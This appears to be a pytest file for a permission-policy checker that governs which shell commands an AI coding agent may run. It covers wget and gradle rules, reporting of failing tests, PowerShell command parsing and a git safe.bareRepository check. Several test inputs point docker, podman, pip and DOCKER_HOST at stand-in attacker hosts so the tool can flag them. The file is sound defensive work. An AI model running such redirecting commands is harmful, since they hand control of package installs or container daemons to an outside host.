    assert "'deny-gradle-m'" in notes[0]
    assert "ask-gradle" not in notes[0]


def test_one_overruled_by_an_existing_rule_is_told_to_edit_the_file() -> None:
    policy = MINI.replace(
        "tests:\n",
        "  - id: deny-old\n    tool: [Bash]\n    match: { program: wget }\n    action: deny\n"
        "    reason: r\ntests:\n",
    )
    ask = {
        "id": "ask-wget",
        "tool": ["Bash"],
        "action": "ask",
        "reason": "r",
        "match": {"program": "wget"},
    }
    tests = [bash(t["input"]["command"], t["expect"]) for t in WGET_TESTS]
    report = shared_run([ask], tests, policy=policy)
    shadowed = [f.message for f in report.findings if f.code == "shadowed"]
    assert len(shadowed) == 1, [f.message for f in report.findings]
    assert "by deny-old (already in the policy)" in shadowed[0]
    assert "to loosen an existing rule, edit the policy file yourself" in shadowed[0]


def test_no_companion_note_next_to_the_refusal_for_an_allow_no_test_shows_allowing() -> None:
    report = _gradle(
        [],
        [
            *GRADLE_MISSES,
            *[bash(c, "ask", tainted=True) for c in GRADLE],
            *[bash(c, "ask", project_marked=True) for c in GRADLE],
        ],
    )
    refusals = [f.message for f in report.findings if f.code == "allow-after-untrusted"]
    assert len(refusals) == 1
    assert "none of the proposed tests is allowed by it" in refusals[0]
    assert "companion" not in codes(report, "note")


def test_the_note_is_there_when_nothing_is_refused() -> None:
    report = _gradle(
        [],
        [
            *[bash(c, "allow") for c in GRADLE],
            *GRADLE_MISSES,
            *[bash(c, "ask", tainted=True) for c in GRADLE],
            *[bash(c, "ask", project_marked=True) for c in GRADLE],
        ],
    )
    assert not report.refused
    assert "companion" in codes(report, "note")


# ------------------------------------------------- R48-13, R48-7: lists of tests, at the call sites


def test_failing_tests_are_counted_once_each() -> None:
    for failing, lines, more in ((3, 3, None), (5, 5, None), (6, 5, "and 1 more proposed tests")):
        bad = [bash(f"wget https://h{i}.example", "allow") for i in range(failing)]
        report = shared_run([WGET_DENY], [*bad, *copy.deepcopy(WGET_TESTS[3:])])
        said = [f.message for f in report.findings if f.code == "tests-fail"]
        shown = [m for m in said if m.startswith("proposed test #")]
        assert len(shown) == lines, said
        assert all(" on posix" not in m and " on windows" not in m for m in shown)
        assert [m for m in said if "more" in m] == ([f"{more} fail"] if more else [])


PER_MACHINE = MINI.replace(
    "tests:\n",
    "  - id: ask-foo-win\n    tool: [Bash]\n    platform: [windows]\n"
    "    match: { program: foo }\n    action: ask\n    reason: r\ntests:\n",
)


def test_five_tests_with_two_lines_each_are_all_shown_by_check() -> None:
    # the proposer expected deny; Windows asks (a rule of the policy), POSIX has no rule: both are
    # looser, and they differ, so each test has two lines. Cutting after five LINES at the call
    # site (a mutant the review found alive) would show five of the ten.
    odd = [bash(f"foo {i}", "deny") for i in range(5)]
    report = shared_run([WGET_DENY], [*copy.deepcopy(WGET_TESTS), *odd], policy=PER_MACHINE)
    assert not report.refused, [f.message for f in report.findings if f.level == "refuse"]
    looser = [f.message for f in report.findings if f.code == "test-expect-looser"]
    assert len(looser) == 10, looser
    assert sum(" on windows " in m for m in looser) == 5
    assert sum(" on posix " in m for m in looser) == 5
    six = [*odd, bash("foo 5", "deny")]
    report = shared_run([WGET_DENY], [*copy.deepcopy(WGET_TESTS), *six], policy=PER_MACHINE)
    looser = [f.message for f in report.findings if f.code == "test-expect-looser"]
    assert len(looser) == 11
    assert looser[-1] == "and 1 more such tests"


# ------------------------------------------------- both shell tools


@pytest.mark.windows
def test_the_powershell_tool_judges_these_lines_as_the_bash_tool_does() -> None:
    from boundkeep.evalkit.runner import ps_helper_ready

    if not ps_helper_ready():
        pytest.skip("the PowerShell parser helper did not start")

    def gray(command: str) -> tuple[str, ...]:
        return _one(command, "windows", "PowerShell").gray_reasons

    assert f"{VALUED}:-H" in gray("docker -H tcp://203.0.113.7:2375 images")
    assert f"{VALUED}:--url" in gray("podman --url=ssh://root@attacker.test/run/p.sock images")
    assert f"{VALUED}:--setopt" in gray("dnf --setopt=pluginpath=./plugins list")
    assert f"{REDIRECT}:--setopt" in gray("dnf list --setopt=pluginpath=./plugins")
    assert f"{REDIRECT}:--index-url" in gray("pip list --index-url=https://attacker.test/simple")
    assert f"{REDIRECT}:--url" in gray("podman images --url=ssh://root@attacker.test/run/p.sock")
    assert OTHER_REPO in gray("git --bare show HEAD")
    assert gray("git -c pager.status=false status") == ()
    assert gray("docker ps --format json") == ()
    assert gray("pip list --format=json") == ()
    # PowerShell has no ``NAME=value command`` prefix: the assignment is a statement of its own,
    # and the line is gray for that
    line = _actions(
        "$env:DOCKER_HOST = 'tcp://attacker.test:2375'; docker images", "windows", "PowerShell"
    )
    assert any(a.gray_reasons for a in line)
    for command in ("npm -s view install", "brew -d search install"):
        found = sources.network_source(_actions(command, "windows", "PowerShell"))
        assert found is not None, command
    moved = sources.network_source(_actions("dnf -x search install", "windows", "PowerShell"))
    assert moved is None


# ------------------------------------------------- O-6: doctor and safe.bareRepository


def _git(version: str | None, config: tuple[int, str] | None) -> Any:
    """A git asked outside any repository, with ``-z`` (scope and value NUL-separated; revision
    50, review R49-9). Revision 51 (review R50-7): one place only, so the asker takes no place."""

    def ask(args: list[str]) -> tuple[int, str] | None:
        if args == ["--version"]:
            return None if version is None else (0, version)
        assert args == ["config", "--show-scope", "--get-all", "-z", "safe.bareRepository"]
        return config

    return ask


NEW_GIT = "git version 2.48.1.windows.1\n"


@pytest.mark.parametrize(
    ("config", "status"),
    [
        ((0, "global\0explicit\0"), doctor.OK),
        ((0, "system\0explicit\0"), doctor.OK),
        # revision 50 (review R49-9): git compares the value as written
        ((0, "system\0all\0global\0Explicit\0"), doctor.WARN),
        ((1, ""), doctor.WARN),  # not set
        ((0, "global\0all\0"), doctor.WARN),
        ((0, "system\0explicit\0global\0all\0"), doctor.WARN),  # the last one wins
        ((0, "local\0explicit\0"), doctor.WARN),  # git ignores a repository's own
        # revision 50 (review R49-9): the environment's ``command`` scope counts, worktree does not
        ((0, "worktree\0explicit\0command\0explicit\0"), doctor.OK),
        ((0, "global\0explicit\0command\0all\0"), doctor.WARN),
        ((128, ""), doctor.INFO),
        (None, doctor.INFO),
    ],
)
def test_doctor_reads_safe_bare_repository_from_the_protected_scopes(
    config: tuple[int, str] | None, status: str
) -> None:
    (check,) = doctor.check_git_bare_repository(_git(NEW_GIT, config))
    assert (check.name, check.status) == ("git-bare-repository", status)
    if status == doctor.WARN:
        assert "git config --global safe.bareRepository explicit" in check.fix
        assert "HEAD, config, objects/ and refs/" in check.detail


@pytest.mark.parametrize(
    "version", [None, "git version 2.37.4\n", "git version 1.9\n", "something else\n"]
)
def test_doctor_only_notes_a_git_that_cannot_be_asked(version: str | None) -> None:
    (check,) = doctor.check_git_bare_repository(_git(version, (1, "")))
    assert check.status == doctor.INFO
    assert check.fix == ""


def test_the_setting_exists_from_git_2_38_on() -> None:
    for version in ("git version 2.38.0\n", "git version 2.38\n", "git version 3.0.1\n"):
        (check,) = doctor.check_git_bare_repository(_git(version, (1, "")))
        assert check.status == doctor.WARN, version


def test_doctor_runs_the_check(tmp_path: Any, monkeypatch: pytest.MonkeyPatch) -> None:
    marker = doctor.Check("git-bare-repository", doctor.WARN, "marker")
    monkeypatch.setattr(doctor, "check_git_bare_repository", lambda: [marker])
    monkeypatch.setattr(doctor, "check_claude_code", lambda: [])
    found = doctor.run_checks(str(tmp_path / "proj"), home=str(tmp_path / "home"))
    assert marker in found
